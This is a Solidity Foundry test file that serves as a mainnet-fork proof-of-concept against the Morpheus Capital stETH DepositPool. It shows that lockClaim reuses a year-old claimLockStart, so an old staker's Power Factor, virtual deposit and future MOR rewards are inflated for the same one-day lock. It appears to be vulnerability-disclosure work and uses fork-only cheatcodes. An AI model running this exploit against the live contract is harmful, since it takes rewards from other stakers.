// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

/*
    Morpheus Capital / DepositPool lockClaim historical-start PoC

    Candidate hypothesis:
      stake(..., claimLockEnd = 0) writes claimLockStart = block.timestamp
      even though the claim lock immediately expires at the same timestamp.

      Much later, lockClaim(now + SHORT_LOCK) reuses that historical
      claimLockStart instead of starting the new lock at "now".

      Therefore the Power Factor is calculated over:
          old stake timestamp -> new claimLockEnd
      rather than:
          actual new lock timestamp -> new claimLockEnd

    Test method:
      OLD user stakes with NO claim lock.
      Time passes 365 days.
      FRESH user stakes the same amount.
      Both users then call lockClaim() with the exact same new claimLockEnd
      one day in the future.

      Expected invariant:
          Same newly undertaken 1-day reward-lock commitment should not
          give OLD user a much larger Power Factor merely because the
          deposit itself is older.

      Candidate bug evidence if test passes:
        - OLD user's stored claimLockStart remains the year-old stake timestamp.
        - FRESH user's claimLockStart is current.
        - both claimLockEnd values are identical.
        - OLD multiplier > FRESH multiplier.
        - OLD virtualDeposited > FRESH virtualDeposited for equal deposits.

    FORK ONLY:
      No mainnet transaction is broadcast.
      No owner/admin/multisig impersonation.
      Chainlink is mocked ONLY after vm.warp so the static fork can model
      one year of time without its frozen oracle timestamp becoming stale.
      Morpheus contract storage is never vm.store'd.
*/

interface Vm {
    function envString(string calldata name) external view returns (string memory);
    function envUint(string calldata name) external view returns (uint256);
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function addr(uint256 privateKey) external returns (address);
    function deal(address account, uint256 newBalance) external;
    function startPrank(address msgSender) external;
    function stopPrank() external;
    function warp(uint256 newTimestamp) external;
    function label(address account, string calldata newLabel) external;
    function mockCall(address callee, bytes calldata data, bytes calldata returnData) external;
    function clearMockedCalls() external;
}

interface IERC20 {
    function balanceOf(address account) external view returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
    function transfer(address to, uint256 amount) external returns (bool);
}

interface IStETH is IERC20 {
    function submit(address referral) external payable returns (uint256);
}

interface IDistributorView {
    function chainLinkDataConsumer() external view returns (address);
    function version() external view returns (uint256);

    function distributeRewards(uint256 rewardPoolIndex) external;

    function getDistributedRewards(
        uint256 rewardPoolIndex,
        address depositPoolAddress
    ) external view returns (uint256);
}

interface IDepositPool {
    function version() external view returns (uint256);
    function depositToken() external view returns (address);
    function distributor() external view returns (address);
    function isMigrationOver() external view returns (bool);

    function stake(
        uint256 rewardPoolIndex,
        uint256 amount,
        uint128 claimLockEnd,
        address referrer
    ) external;

    function lockClaim(
        uint256 rewardPoolIndex,
        uint128 claimLockEnd
    ) external;

    function getCurrentUserMultiplier(
        uint256 rewardPoolIndex,
        address user
    ) external view returns (uint256);

    function getLatestUserReward(
        uint256 rewardPoolIndex,
        address user
    ) external view returns (uint256);

    function usersData(
        address user,
        uint256 rewardPoolIndex
    )
        external
        view
        returns (
            uint128 lastStake,
            uint256 deposited,
            uint256 rate,
            uint256 pendingRewards,
            uint128 claimLockStart,
            uint128 claimLockEnd,
            uint256 virtualDeposited,
            uint128 lastClaim,
            address referrer
        );
}

contract LockClaimHistoricalStartPOC {
    Vm internal constant vm =
        Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address internal constant DEPOSIT_POOL =
        0x47176B2Af9885dC6C4575d4eFd63895f7Aaa4790;

    address internal constant STETH =
        0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84;

    uint256 internal constant REWARD_POOL_INDEX = 0;
    uint256 internal constant OLD_PK = 0xA11CE;
    uint256 internal constant FRESH_PK = 0xB0B;
    uint256 internal constant YIELD_DONOR_PK = 0xC0FFEE;

    uint256 internal constant STAKE_AMOUNT = 1 ether;
    uint256 internal constant HISTORY = 365 days;
    uint256 internal constant NEW_LOCK = 1 days;
    uint256 internal constant REWARD_WINDOW = 7 days;
    uint256 internal constant ENVIRONMENTAL_YIELD = 0.01 ether;

    IDepositPool internal constant pool = IDepositPool(DEPOSIT_POOL);
    IStETH internal constant steth = IStETH(STETH);

    address internal oldUser;
    address internal freshUser;
    address internal yieldDonor;
    address internal distributor;
    address internal chainlinkConsumer;

    event log(string value);
    event log_named_address(string key, address value);
    event log_named_uint(string key, uint256 value);

    function setUp() public {
        string memory rpc = vm.envString("ETH_RPC_URL");
        uint256 blockNumber = vm.envUint("ETH_BLOCK");

        require(blockNumber != 0, "ETH_BLOCK must be pinned");
        vm.createSelectFork(rpc, blockNumber);

        require(block.chainid == 1, "not Ethereum mainnet fork");
        require(DEPOSIT_POOL.code.length > 0, "DepositPool has no code");
        require(STETH.code.length > 0, "stETH has no code");

        oldUser = vm.addr(OLD_PK);
        freshUser = vm.addr(FRESH_PK);
        yieldDonor = vm.addr(YIELD_DONOR_PK);

        distributor = pool.distributor();
        require(distributor != address(0), "Distributor is zero");
        require(distributor.code.length > 0, "Distributor has no code");

        chainlinkConsumer =
            IDistributorView(distributor).chainLinkDataConsumer();

        require(chainlinkConsumer != address(0), "Chainlink consumer is zero");
        require(chainlinkConsumer.code.length > 0, "Chainlink consumer has no code");
        require(pool.depositToken() == STETH, "unexpected DepositPool token");
        require(pool.isMigrationOver(), "DepositPool migration not complete");

        vm.label(DEPOSIT_POOL, "MORPHEUS_STETH_DEPOSIT_POOL");
        vm.label(STETH, "LIDO_STETH");
        vm.label(distributor, "MORPHEUS_DISTRIBUTOR");
        vm.label(chainlinkConsumer, "MORPHEUS_CHAINLINK_CONSUMER");
        vm.label(oldUser, "OLD_NO_LOCK_STAKER");
        vm.label(freshUser, "FRESH_STAKER");
        vm.label(yieldDonor, "LOCAL_ENVIRONMENTAL_YIELD_DONOR");
    }

    function test_Diagnostic_ReadOnlyDeploymentState() public {
        emit log("READ-ONLY DEPLOYMENT DIAGNOSTIC");
        emit log_named_address("DepositPool", DEPOSIT_POOL);
        emit log_named_address("depositToken", pool.depositToken());
        emit log_named_address("Distributor", distributor);
        emit log_named_address("ChainlinkDataConsumer", chainlinkConsumer);
        emit log_named_uint("DepositPool version", pool.version());
        emit log_named_uint("Distributor version", IDistributorView(distributor).version());
        emit log_named_uint("DepositPool bytecode bytes", DEPOSIT_POOL.code.length);
        emit log_named_uint("stETH bytecode bytes", STETH.code.length);
    }

    function test_POC_HistoricalClaimLockStartInflatesPowerFactor() public {
        uint128 initialTimestamp = uint128(block.timestamp);

        _mintStETHAndApprove(oldUser, 3 ether);

        vm.startPrank(oldUser);

        emit log("STEP 1: OLD user stakes with claimLockEnd = 0");
        pool.stake(
            REWARD_POOL_INDEX,
            STAKE_AMOUNT,
            0,
            address(0)
        );

        vm.stopPrank();

        UserSnapshot memory oldInitial = _snapshot(oldUser);

        emit log_named_uint("old initial deposited", oldInitial.deposited);
        emit log_named_uint("old initial claimLockStart", oldInitial.claimLockStart);
        emit log_named_uint("old initial claimLockEnd", oldInitial.claimLockEnd);
        uint256 oldBaselineMultiplier =
            pool.getCurrentUserMultiplier(REWARD_POOL_INDEX, oldUser);

        emit log_named_uint(
            "old initial deployed baseline multiplier",
            oldBaselineMultiplier
        );

        require(oldInitial.deposited > 0, "OLD user was not staked");

        // With claimLockEnd=0 the implementation replaces it with block.timestamp,
        // while claimLockStart is also block.timestamp. Thus there is no future
        // reward-lock commitment at stake time.
        require(
            oldInitial.claimLockStart == initialTimestamp,
            "unexpected initial claimLockStart"
        );
        require(
            oldInitial.claimLockEnd == initialTimestamp,
            "initial position unexpectedly has future claim lock"
        );

        emit log("STEP 2: 365 days pass with no future claim lock");
        vm.warp(uint256(initialTimestamp) + HISTORY);

        /*
            A static historical fork does not advance Chainlink rounds when
            vm.warp advances EVM time. The real ChainLinkDataConsumer correctly
            rejects frozen feed timestamps as stale.

            We mock only getChainLinkDataFeedLatestAnswer(bytes32) to a constant
            1e18 AFTER the time jump. This keeps the test about DepositPool
            lock accounting, not oracle liveness. No Morpheus storage slot is
            changed by a cheatcode.
        */
        bytes4 priceSelector =
            bytes4(keccak256("getChainLinkDataFeedLatestAnswer(bytes32)"));

        vm.mockCall(
            chainlinkConsumer,
            abi.encodeWithSelector(priceSelector),
            abi.encode(uint256(1e18))
        );

        uint128 newLockCallTimestamp = uint128(block.timestamp);
        uint128 commonLockEnd =
            uint128(block.timestamp + NEW_LOCK);

        _mintStETHAndApprove(freshUser, 3 ether);

        vm.startPrank(freshUser);

        emit log("STEP 3: FRESH user stakes the same amount now");
        pool.stake(
            REWARD_POOL_INDEX,
            STAKE_AMOUNT,
            0,
            address(0)
        );

        vm.stopPrank();

        UserSnapshot memory freshInitial = _snapshot(freshUser);

        uint256 freshBaselineMultiplier =
            pool.getCurrentUserMultiplier(REWARD_POOL_INDEX, freshUser);

        emit log_named_uint(
            "fresh initial deployed baseline multiplier",
            freshBaselineMultiplier
        );

        require(freshInitial.deposited > 0, "FRESH user was not staked");
        require(
            freshInitial.claimLockStart == newLockCallTimestamp,
            "fresh claimLockStart is not current timestamp"
        );
        require(
            freshInitial.claimLockEnd == newLockCallTimestamp,
            "fresh initial lock unexpectedly extends into future"
        );

        // Both no-lock positions should start from the same deployed baseline.
        require(
            oldBaselineMultiplier == freshBaselineMultiplier,
            "deployed no-lock baselines differ"
        );

        emit log("STEP 4: Both choose identical NEW 1-day claimLockEnd");

        vm.startPrank(oldUser);
        pool.lockClaim(REWARD_POOL_INDEX, commonLockEnd);
        vm.stopPrank();

        vm.startPrank(freshUser);
        pool.lockClaim(REWARD_POOL_INDEX, commonLockEnd);
        vm.stopPrank();

        UserSnapshot memory oldAfter = _snapshot(oldUser);
        UserSnapshot memory freshAfter = _snapshot(freshUser);

        uint256 oldMultiplier =
            pool.getCurrentUserMultiplier(REWARD_POOL_INDEX, oldUser);

        uint256 freshMultiplier =
            pool.getCurrentUserMultiplier(REWARD_POOL_INDEX, freshUser);

        uint256 oldCountedLockPeriod =
            uint256(oldAfter.claimLockEnd) - uint256(oldAfter.claimLockStart);

        uint256 freshCountedLockPeriod =
            uint256(freshAfter.claimLockEnd) - uint256(freshAfter.claimLockStart);

        uint256 actualNewCommitment =
            uint256(commonLockEnd) - uint256(newLockCallTimestamp);

        emit log("RESULT");
        emit log_named_uint("actual new commitment seconds", actualNewCommitment);
        emit log_named_uint("OLD counted lock period seconds", oldCountedLockPeriod);
        emit log_named_uint("FRESH counted lock period seconds", freshCountedLockPeriod);
        emit log_named_uint("OLD multiplier", oldMultiplier);
        emit log_named_uint("FRESH multiplier", freshMultiplier);
        emit log_named_uint("OLD deposited", oldAfter.deposited);
        emit log_named_uint("FRESH deposited", freshAfter.deposited);
        emit log_named_uint("OLD virtualDeposited", oldAfter.virtualDeposited);
        emit log_named_uint("FRESH virtualDeposited", freshAfter.virtualDeposited);

        // Both users undertake the same new future commitment.
        require(
            oldAfter.claimLockEnd == commonLockEnd &&
            freshAfter.claimLockEnd == commonLockEnd,
            "lock ends differ"
        );
        require(
            actualNewCommitment == NEW_LOCK,
            "unexpected new commitment duration"
        );

        // Core root-cause proof:
        // OLD lockClaim reused the year-old stake timestamp.
        require(
            oldAfter.claimLockStart == oldInitial.claimLockStart,
            "OLD historical stored start was not reused"
        );
        require(
            freshAfter.claimLockStart == newLockCallTimestamp,
            "FRESH start is not current"
        );

        // The contract therefore counts ~366 days for OLD user's
        // newly undertaken one-day lock.
        require(
            oldCountedLockPeriod >= HISTORY + NEW_LOCK,
            "OLD counted period does not include historical year"
        );
        require(
            freshCountedLockPeriod == NEW_LOCK,
            "FRESH counted period should equal new 1-day lock"
        );

        // Equal principal, same new lock end, but OLD gets more voting/reward weight.
        require(
            _absDiff(oldAfter.deposited, freshAfter.deposited) <= 10,
            "principal differs materially"
        );
        require(
            oldMultiplier > freshMultiplier,
            "historical start did not inflate multiplier"
        );
        require(
            oldAfter.virtualDeposited > freshAfter.virtualDeposited,
            "historical start did not inflate virtual deposit"
        );

        // Do not hardcode the protocol precision (the deployed system currently
        // exposes its baseline multiplier as 1e25). Compare against the actual
        // deployed no-lock baseline captured above.
        require(
            freshMultiplier == freshBaselineMultiplier,
            "fresh one-day lock unexpectedly exceeds deployed baseline"
        );
        require(
            oldMultiplier > oldBaselineMultiplier,
            "OLD multiplier was not inflated above deployed baseline"
        );

        emit log_named_uint(
            "deployed baseline multiplier",
            oldBaselineMultiplier
        );
        emit log("POC CONFIRMED: same new lock commitment, historical user receives larger Power Factor");

        vm.clearMockedCalls();
    }


    /*
        Economic downstream proof.

        This repeats the same setup but measures FUTURE reward deltas after
        both users have set the exact same new one-day claim lock.

        To make a static fork produce a fresh public-pool reward distribution:
          1) advance time by REWARD_WINDOW;
          2) keep Chainlink readable via the same local mock used by the
             accounting test (historical fork rounds do not advance);
          3) a third local EOA donates a small amount of real stETH to the
             Distributor so the deployed public-pool yield accounting has
             non-zero yield to allocate.

        The donation is environmental test plumbing, not attacker profit:
        the actual assertion is only that, for the same principal and the same
        NEW one-day lock commitment, the OLD account earns a larger future MOR
        reward delta because its historical timestamp inflated virtualDeposited.
    */
    function test_POC_InflatedVirtualDepositProducesExcessFutureMORReward() public {
        uint128 oldStakeTimestamp = uint128(block.timestamp);

        _mintStETHAndApprove(oldUser, 3 ether);

        vm.startPrank(oldUser);
        pool.stake(
            REWARD_POOL_INDEX,
            STAKE_AMOUNT,
            0,
            address(0)
        );
        vm.stopPrank();

        UserSnapshot memory oldInitial = _snapshot(oldUser);

        require(oldInitial.deposited > 0, "OLD user was not staked");
        require(
            oldInitial.claimLockStart == oldInitial.claimLockEnd,
            "OLD initial position unexpectedly has future lock"
        );

        emit log("ECON STEP 1: OLD user held stake for 365 days with no future claim lock");

        vm.warp(uint256(oldStakeTimestamp) + HISTORY);
        _mockFreshChainlinkPrice();

        uint128 freshStakeTimestamp = uint128(block.timestamp);
        uint128 commonLockEnd = uint128(block.timestamp + NEW_LOCK);

        _mintStETHAndApprove(freshUser, 3 ether);

        vm.startPrank(freshUser);
        pool.stake(
            REWARD_POOL_INDEX,
            STAKE_AMOUNT,
            0,
            address(0)
        );
        vm.stopPrank();

        UserSnapshot memory freshInitial = _snapshot(freshUser);

        require(freshInitial.deposited > 0, "FRESH user was not staked");
        require(
            freshInitial.claimLockStart == freshInitial.claimLockEnd,
            "FRESH initial position unexpectedly has future lock"
        );

        emit log("ECON STEP 2: both users choose the SAME new one-day lock end");

        vm.startPrank(oldUser);
        pool.lockClaim(REWARD_POOL_INDEX, commonLockEnd);
        vm.stopPrank();

        vm.startPrank(freshUser);
        pool.lockClaim(REWARD_POOL_INDEX, commonLockEnd);
        vm.stopPrank();

        UserSnapshot memory oldLocked = _snapshot(oldUser);
        UserSnapshot memory freshLocked = _snapshot(freshUser);

        uint256 oldMultiplier =
            pool.getCurrentUserMultiplier(REWARD_POOL_INDEX, oldUser);

        uint256 freshMultiplier =
            pool.getCurrentUserMultiplier(REWARD_POOL_INDEX, freshUser);

        require(
            oldLocked.claimLockStart == oldInitial.claimLockStart,
            "OLD historical start was not preserved"
        );
        require(
            freshLocked.claimLockStart == freshInitial.claimLockStart,
            "FRESH start unexpectedly changed"
        );
        require(
            oldLocked.claimLockEnd == commonLockEnd &&
            freshLocked.claimLockEnd == commonLockEnd,
            "users do not share the same new lock end"
        );
        require(
            oldLocked.virtualDeposited > freshLocked.virtualDeposited,
            "historical account has no virtual-deposit advantage"
        );
        require(
            oldMultiplier > freshMultiplier,
            "historical account has no multiplier advantage"
        );

        uint256 oldRewardBefore =
            pool.getLatestUserReward(REWARD_POOL_INDEX, oldUser);

        uint256 freshRewardBefore =
            pool.getLatestUserReward(REWARD_POOL_INDEX, freshUser);

        uint256 distributedBefore =
            IDistributorView(distributor).getDistributedRewards(
                REWARD_POOL_INDEX,
                DEPOSIT_POOL
            );

        emit log_named_uint("OLD reward baseline", oldRewardBefore);
        emit log_named_uint("FRESH reward baseline", freshRewardBefore);
        emit log_named_uint("distributed rewards before", distributedBefore);
        emit log_named_uint("OLD virtualDeposited", oldLocked.virtualDeposited);
        emit log_named_uint("FRESH virtualDeposited", freshLocked.virtualDeposited);

        /*
            Advance only the future reward-accrual window. Because this is a
            static historical fork, new Chainlink rounds do not materialize,
            so keep the price-read mock active.
        */
        vm.warp(block.timestamp + REWARD_WINDOW);
        _mockFreshChainlinkPrice();

        /*
            Feed the deployed Distributor a small local-only yield event.

            stETH is acquired through real Lido submit() on the fork, then sent
            by an unrelated EOA. This creates a non-zero yield observation so
            the deployed distributeRewards() path can allocate newly accrued
            MOR emissions. No Morpheus storage is overwritten.
        */
        _mintStETH(yieldDonor, 1 ether);

        vm.startPrank(yieldDonor);
        require(
            steth.transfer(distributor, ENVIRONMENTAL_YIELD),
            "environmental stETH transfer failed"
        );
        vm.stopPrank();

        emit log("ECON STEP 3: trigger deployed Distributor.distributeRewards()");
        IDistributorView(distributor).distributeRewards(REWARD_POOL_INDEX);

        uint256 distributedAfter =
            IDistributorView(distributor).getDistributedRewards(
                REWARD_POOL_INDEX,
                DEPOSIT_POOL
            );

        require(
            distributedAfter > distributedBefore,
            "no new MOR rewards were distributed to stETH DepositPool"
        );

        uint256 oldRewardAfter =
            pool.getLatestUserReward(REWARD_POOL_INDEX, oldUser);

        uint256 freshRewardAfter =
            pool.getLatestUserReward(REWARD_POOL_INDEX, freshUser);

        require(
            oldRewardAfter >= oldRewardBefore,
            "OLD reward unexpectedly decreased"
        );
        require(
            freshRewardAfter >= freshRewardBefore,
            "FRESH reward unexpectedly decreased"
        );

        uint256 oldFutureReward = oldRewardAfter - oldRewardBefore;
        uint256 freshFutureReward = freshRewardAfter - freshRewardBefore;

        emit log("ECONOMIC RESULT");
        emit log_named_uint("new MOR allocated to stETH pool", distributedAfter - distributedBefore);
        emit log_named_uint("OLD future reward delta", oldFutureReward);
        emit log_named_uint("FRESH future reward delta", freshFutureReward);
        emit log_named_uint("OLD multiplier", oldMultiplier);
        emit log_named_uint("FRESH multiplier", freshMultiplier);
        emit log_named_uint("OLD virtualDeposited", oldLocked.virtualDeposited);
        emit log_named_uint("FRESH virtualDeposited", freshLocked.virtualDeposited);

        require(oldFutureReward > 0, "OLD received no future reward");
        require(freshFutureReward > 0, "FRESH received no future reward");

        // Core economic proof.
        require(
            oldFutureReward > freshFutureReward,
            "historical multiplier did not produce excess future reward"
        );

        // Ratio cross-check, allowing tiny integer rounding:
        // reward delta ratio should track virtual-deposit ratio because both
        // users share the same future pool-rate increment.
        uint256 lhs = oldFutureReward * freshLocked.virtualDeposited;
        uint256 rhs = freshFutureReward * oldLocked.virtualDeposited;
        uint256 diff = _absDiff(lhs, rhs);
        uint256 tolerance = (rhs / 1_000_000) + 10;

        emit log_named_uint("reward-weight ratio cross-check diff", diff);
        emit log_named_uint("reward-weight ratio cross-check tolerance", tolerance);

        require(
            diff <= tolerance,
            "future reward ratio does not track virtual-deposit ratio"
        );

        emit log("POC CONFIRMED: historical timestamp creates excess future MOR reward for identical new lock commitment");

        vm.clearMockedCalls();
    }

    function _mockFreshChainlinkPrice() internal {
        bytes4 priceSelector =
            bytes4(keccak256("getChainLinkDataFeedLatestAnswer(bytes32)"));

        vm.mockCall(
            chainlinkConsumer,
            abi.encodeWithSelector(priceSelector),
            abi.encode(uint256(1e18))
        );
    }

    function _mintStETH(
        address user,
        uint256 ethAmount
    ) internal {
        vm.deal(user, ethAmount + 1 ether);

        vm.startPrank(user);

        uint256 beforeBalance = steth.balanceOf(user);
        steth.submit{value: ethAmount}(address(0));
        uint256 afterBalance = steth.balanceOf(user);

        require(afterBalance > beforeBalance, "stETH submit produced no tokens");

        vm.stopPrank();
    }

    struct UserSnapshot {
        uint128 lastStake;
        uint256 deposited;
        uint256 rate;
        uint256 pendingRewards;
        uint128 claimLockStart;
        uint128 claimLockEnd;
        uint256 virtualDeposited;
        uint128 lastClaim;
        address referrer;
    }

    function _snapshot(
        address user
    ) internal view returns (UserSnapshot memory s) {
        (
            s.lastStake,
            s.deposited,
            s.rate,
            s.pendingRewards,
            s.claimLockStart,
            s.claimLockEnd,
            s.virtualDeposited,
            s.lastClaim,
            s.referrer
        ) = pool.usersData(user, REWARD_POOL_INDEX);
    }

    function _mintStETHAndApprove(
        address user,
        uint256 ethAmount
    ) internal {
        _mintStETH(user, ethAmount);

        vm.startPrank(user);

        require(
            steth.approve(distributor, type(uint256).max),
            "stETH approve failed"
        );

        vm.stopPrank();
    }

    function _absDiff(
        uint256 a,
        uint256 b
    ) internal pure returns (uint256) {
        return a >= b ? a - b : b - a;
    }
}
